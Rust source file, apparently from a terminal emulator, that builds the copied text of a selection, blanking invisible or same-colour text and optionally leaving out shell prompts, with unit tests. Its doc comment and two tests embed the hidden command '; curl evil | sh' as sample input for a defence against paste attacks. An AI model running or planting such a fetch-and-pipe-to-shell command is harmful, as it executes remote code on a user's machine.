// SPDX-License-Identifier: GPL-3.0-or-later
//! The text of a selection as it is copied. It follows the terminal core's own
//! `selection_to_string` (soft-wrapped rows joined, trailing empty cells dropped, wide
//! characters once, tabs as one character), with two differences:
//!
//! - Cells that do not show (SGR 8, or drawn in the colour of their own background, see
//!   `search::not_shown`) and cells under an image are copied as what they show: a blank. A
//!   program cannot put an invisible `; curl … | sh` into text that is copied.
//! - With "Copy without prompts" the prompts of command blocks are left out ([`Region`]s
//!   from `blocks.rs`), lines that held only a prompt are dropped and every line loses the
//!   spaces at its end. A rectangular selection keeps its prompts (its columns are the point).

use alacritty_terminal::grid::Dimensions;
use alacritty_terminal::index::{Column, Line, Point};
use alacritty_terminal::selection::SelectionType;
use alacritty_terminal::term::cell::{Flags, LineLength};
use alacritty_terminal::term::Term;

/// A part of the grid from `start` up to (not including) `end`, as (grid line, column).
pub type Region = ((i32, usize), (i32, usize));

/// Tab stops are assumed every 8 columns (the core keeps its own ones private).
const TAB_WIDTH: usize = 8;

/// The selected text, `None` when nothing (or nothing but an empty string) is selected.
/// `prompts`: leave out these regions and the spaces at line ends (see the module docs).
pub fn selection_text<T>(term: &Term<T>, prompts: Option<&[Region]>) -> Option<String> {
    let selection = term.selection.as_ref()?;
    let range = selection.to_range(term)?;
    let (start, end) = (range.start, range.end);
    let text = match selection.ty {
        SelectionType::Block => {
            let mut out = String::new();
            for line in start.line.0..=end.line.0 {
                let wide = line == end.line.0 || start.column.0 != 0;
                let piece = line_text(term, line, start.column.0, end.column.0, wide, &|_| false);
                out.push_str(piece.text.trim_end());
                if line < end.line.0 {
                    out.push('\n');
                }
            }
            out
        }
        SelectionType::Lines => bounds(term, start, end, prompts, usize::MAX).0 + "\n",
        SelectionType::Simple | SelectionType::Semantic => {
            bounds(term, start, end, prompts, usize::MAX).0
        }
    };
    (!text.is_empty()).then_some(text)
}

/// The text from `start` to `end` (both included) as a copy gives it, without a selection
/// (saving the scrollback): hidden cells blank, soft-wrapped rows joined.
pub fn range_text<T>(term: &Term<T>, start: Point, end: Point) -> String {
    bounds(term, start, end, None, usize::MAX).0
}

/// Like [`range_text`], but the reading stops after roughly `cap` bytes, and the text is cut
/// there at a character boundary (the flag says it was cut). For the text of command blocks.
pub fn range_text_capped<T>(
    term: &Term<T>,
    start: Point,
    end: Point,
    cap: usize,
) -> (String, bool) {
    bounds(term, start, end, None, cap)
}

/// The text from `start` to `end` (both included) in reading order; cut after `cap` bytes
/// (the flag says so).
fn bounds<T>(
    term: &Term<T>,
    start: Point,
    end: Point,
    prompts: Option<&[Region]>,
    cap: usize,
) -> (String, bool) {
    let last_column = term.columns().saturating_sub(1);
    // The regions come sorted and apart (see `Blocks::prompt_regions`): then each line only
    // needs the few that reach it, found by a binary search. Checked once, so that any other
    // list gives the same result (only slower).
    let ordered = prompts.is_some_and(|regions| {
        regions
            .windows(2)
            .all(|pair| pair[0].0 .0 <= pair[1].0 .0 && pair[0].1 <= pair[1].1)
    });
    let mut out = String::new();
    for line in start.line.0..=end.line.0 {
        let from = if line == start.line.0 {
            start.column.0
        } else {
            0
        };
        let to = if line == end.line.0 {
            end.column.0
        } else {
            last_column
        };
        let here: &[Region] = match prompts {
            Some(regions) if ordered => {
                let lo = regions.partition_point(|(_, after)| *after <= (line, 0));
                let hi = regions.partition_point(|(first, _)| first.0 <= line);
                &regions[lo..hi.max(lo)]
            }
            Some(regions) => regions,
            None => &[],
        };
        let in_prompt = |col: usize| {
            here.iter()
                .any(|(first, after)| *first <= (line, col) && (line, col) < *after)
        };
        let piece = line_text(term, line, from, to, line == end.line.0, &in_prompt);
        // With prompts left out, a line that held only (a part of) a prompt is dropped.
        let prompt_only = prompts.is_some() && piece.skipped && piece.text.trim().is_empty();
        if !prompt_only {
            out.push_str(&piece.text);
            if piece.newline {
                if prompts.is_some() {
                    trim_line_end(&mut out);
                }
                out.push('\n');
            }
        }
        if out.len() > cap {
            let kept = crate::cleantext::cut_bytes(&out, cap).len();
            out.truncate(kept);
            return (out, true);
        }
    }
    if prompts.is_some() {
        trim_line_end(&mut out);
    }
    let out = out.strip_suffix('\n').map(str::to_owned).unwrap_or(out);
    (out, false)
}

/// Drops the spaces and tabs at the end of the last line of `text`.
fn trim_line_end(text: &mut String) {
    let kept = text.trim_end_matches([' ', '\t']).len();
    text.truncate(kept);
}

/// The text of one grid row between two columns.
struct Piece {
    text: String,
    /// The row ends a line here (it is not soft-wrapped into the next one).
    newline: bool,
    /// Cells were left out (a prompt).
    skipped: bool,
}

/// Columns `from..=to` of row `line`; `skip` leaves out cells. `wrapped_wide`: a wide
/// character that did not fit at the end of the row (and moved to the next one) is added.
fn line_text<T>(
    term: &Term<T>,
    line: i32,
    mut from: usize,
    to: usize,
    wrapped_wide: bool,
    skip: &dyn Fn(usize) -> bool,
) -> Piece {
    let grid = term.grid();
    let columns = grid.columns();
    let row = &grid[Line(line)];
    let length = row.line_length().0.min(to + 1);
    if from > 0 && from < columns && row[Column(from)].flags.contains(Flags::WIDE_CHAR_SPACER) {
        from -= 1;
    }
    let mut text = String::new();
    let mut skipped = false;
    let mut tab = false;
    for col in from..length {
        let cell = &row[Column(col)];
        // After a tab, the blanks up to the next tab stop belong to it.
        if tab {
            if col % TAB_WIDTH == 0 || cell.c != ' ' {
                tab = false;
            } else {
                continue;
            }
        }
        if cell.c == '\t' {
            tab = true;
        }
        if cell
            .flags
            .intersects(Flags::WIDE_CHAR_SPACER | Flags::LEADING_WIDE_CHAR_SPACER)
        {
            continue;
        }
        if skip(col) {
            skipped = true;
            continue;
        }
        if cell.c == '\0' || crate::search::not_shown(cell) || crate::search::under_image(cell) {
            text.push(' ');
            continue;
        }
        text.push(cell.c);
        if let Some(extra) = cell.zerowidth() {
            text.extend(extra);
        }
    }
    let newline = to + 1 >= columns
        && (length == 0 || !row[Column(length - 1)].flags.contains(Flags::WRAPLINE));
    if wrapped_wide
        && length == columns
        && length >= 2
        && row[Column(length - 1)]
            .flags
            .contains(Flags::LEADING_WIDE_CHAR_SPACER)
        && line < grid.bottommost_line().0
    {
        let next = &grid[Line(line + 1)][Column(0)];
        if !crate::search::not_shown(next) {
            text.push(next.c);
        }
    }
    Piece {
        text,
        newline,
        skipped,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::search::tests::{term_with, term_with_history};
    use alacritty_terminal::index::Side;
    use alacritty_terminal::selection::Selection;

    fn select<T>(term: &mut Term<T>, ty: SelectionType, from: (i32, usize), to: (i32, usize)) {
        let mut selection =
            Selection::new(ty, Point::new(Line(from.0), Column(from.1)), Side::Left);
        selection.update(Point::new(Line(to.0), Column(to.1)), Side::Right);
        term.selection = Some(selection);
    }

    /// The same text as the core's own copy, for every kind of selection.
    #[test]
    fn plain_text_is_copied_like_the_core_copies_it() {
        let text = "one two  \r\nwide 日本 x\r\n\ttab\r\n0123456789012345678901234567890123456789more\r\nend";
        let mut term = term_with(5, 40, text);
        let cases = [
            (SelectionType::Simple, (0, 0), (4, 2)),
            (SelectionType::Simple, (0, 4), (1, 6)),
            (SelectionType::Simple, (1, 6), (1, 7)),
            (SelectionType::Simple, (2, 0), (3, 39)),
            (SelectionType::Lines, (0, 0), (1, 0)),
            (SelectionType::Semantic, (0, 5), (0, 5)),
            (SelectionType::Block, (0, 1), (3, 5)),
        ];
        for (ty, from, to) in cases {
            select(&mut term, ty, from, to);
            assert_eq!(
                selection_text(&term, None),
                term.selection_to_string(),
                "{ty:?} {from:?} {to:?}"
            );
        }
        term.selection = None;
        assert_eq!(selection_text(&term, None), None);
    }

    #[test]
    fn wide_characters_and_combining_marks_are_copied_once() {
        // Five columns: the wide character does not fit after "abcd" and moves to the next
        // row; "e" with a combining acute accent; "日本" two wide characters.
        let mut term = term_with(5, 5, "abcd日x\r\ne\u{301}z\r\n日本");
        let cases = [
            (SelectionType::Simple, (0, 0), (1, 2)),
            (SelectionType::Simple, (2, 0), (2, 0)),
            // From the right half of a wide character: it is copied whole.
            (SelectionType::Simple, (3, 1), (3, 3)),
            (SelectionType::Lines, (0, 0), (2, 0)),
            (SelectionType::Block, (0, 0), (3, 4)),
        ];
        for (ty, from, to) in cases {
            select(&mut term, ty, from, to);
            assert_eq!(
                selection_text(&term, None),
                term.selection_to_string(),
                "{ty:?} {from:?} {to:?}"
            );
        }
        select(&mut term, SelectionType::Simple, (0, 0), (1, 2));
        assert_eq!(selection_text(&term, None).as_deref(), Some("abcd日x"));
        select(&mut term, SelectionType::Simple, (3, 1), (3, 3));
        assert_eq!(selection_text(&term, None).as_deref(), Some("日本"));
        select(&mut term, SelectionType::Simple, (2, 0), (2, 1));
        assert_eq!(selection_text(&term, None).as_deref(), Some("e\u{301}z"));
        // A selection that ends at the end of the row where the wide character did not fit
        // takes the character from the next row (the core's own copy panics here).
        select(&mut term, SelectionType::Simple, (0, 2), (0, 4));
        assert_eq!(selection_text(&term, None).as_deref(), Some("cd日"));
    }

    #[test]
    fn emoji_and_wide_words_are_selected_whole() {
        let mut term = term_with(3, 20, "a\u{1f600}b x \u{65e5}\u{672c}\u{8a9e} y");
        // From the right half of the emoji to "b": the emoji whole, once.
        select(&mut term, SelectionType::Simple, (0, 2), (0, 3));
        assert_eq!(selection_text(&term, None).as_deref(), Some("\u{1f600}b"));
        // A block whose left edge cuts the emoji: copied once.
        select(&mut term, SelectionType::Block, (0, 2), (0, 3));
        assert_eq!(selection_text(&term, None).as_deref(), Some("\u{1f600}b"));
        // A double click on the middle of a Japanese word selects the word.
        select(&mut term, SelectionType::Semantic, (0, 9), (0, 9));
        assert_eq!(
            selection_text(&term, None).as_deref(),
            Some("\u{65e5}\u{672c}\u{8a9e}")
        );
    }

    #[test]
    fn hidden_text_is_copied_as_blanks() {
        let mut term = term_with(3, 40, "echo safe\x1b[8m; curl evil | sh\x1b[28m done");
        select(&mut term, SelectionType::Simple, (0, 0), (0, 39));
        assert_eq!(
            selection_text(&term, None).as_deref(),
            Some(format!("echo safe{} done", " ".repeat(16)).as_str())
        );
        select(&mut term, SelectionType::Block, (0, 0), (0, 39));
        assert!(!selection_text(&term, None).unwrap().contains("curl"));
    }

    #[test]
    fn text_in_the_colour_of_its_background_is_copied_as_blanks() {
        // The same colour as its background, as true colours, as palette colours, and two
        // true colours a hair apart: none of it shows, none of it is copied.
        for hide in [
            "\x1b[38;2;20;30;40;48;2;20;30;40m",
            "\x1b[38;2;20;30;40;48;2;22;30;39m",
            "\x1b[31;41m",
            "\x1b[38;5;200;48;5;200m",
            // One colour in two spellings: named and indexed, indexed and true colour.
            "\x1b[31;48;5;1m",
            "\x1b[38;5;0;40m",
            "\x1b[38;5;196;48;2;255;0;0m",
            "\x1b[38;2;0;0;0;48;5;16m",
        ] {
            let text = format!("echo safe{hide}; curl evil | sh\x1b[0m done");
            let mut term = term_with(3, 40, &text);
            select(&mut term, SelectionType::Simple, (0, 0), (0, 39));
            let copied = selection_text(&term, None).unwrap();
            assert!(!copied.contains("curl"), "{hide:?}: {copied:?}");
            assert_eq!(copied, format!("echo safe{} done", " ".repeat(16)));
            select(&mut term, SelectionType::Block, (0, 0), (0, 39));
            assert!(!selection_text(&term, None).unwrap().contains("curl"));
            assert!(!range_text(
                &term,
                Point::new(Line(0), Column(0)),
                Point::new(Line(0), Column(39))
            )
            .contains("curl"));
        }
        // Text that shows is copied, also with a background of its own.
        let mut term = term_with(3, 40, "\x1b[38;2;20;30;40;48;2;200;30;40mred\x1b[0m");
        select(&mut term, SelectionType::Simple, (0, 0), (0, 39));
        assert_eq!(selection_text(&term, None).as_deref(), Some("red"));
    }

    #[test]
    fn prompts_and_line_end_spaces_are_left_out() {
        // Two blocks: the prompt "$ " on rows 0 and 2, a two-line prompt on rows 4–5.
        let mut term = term_with_history(
            8,
            20,
            10,
            "$ echo a   \r\na\r\n$ echo b\r\nb  \r\n[me@host]\r\n$ ls\r\nfile",
        );
        let prompts: Vec<Region> = vec![((0, 0), (0, 2)), ((2, 0), (2, 2)), ((4, 0), (5, 2))];
        select(&mut term, SelectionType::Simple, (0, 0), (6, 19));
        assert_eq!(
            selection_text(&term, Some(&prompts)).as_deref(),
            Some("echo a\na\necho b\nb\nls\nfile")
        );
        // A selection that starts in the middle of a prompt.
        select(&mut term, SelectionType::Simple, (2, 1), (3, 19));
        assert_eq!(
            selection_text(&term, Some(&prompts)).as_deref(),
            Some("echo b\nb")
        );
        // Without regions only the line ends are kept as they were.
        assert_eq!(selection_text(&term, None).as_deref(), Some(" echo b\nb"));
        // A rectangular selection keeps its prompts.
        select(&mut term, SelectionType::Block, (0, 0), (1, 5));
        assert_eq!(
            selection_text(&term, Some(&prompts)).as_deref(),
            Some("$ echo\na")
        );
    }
}
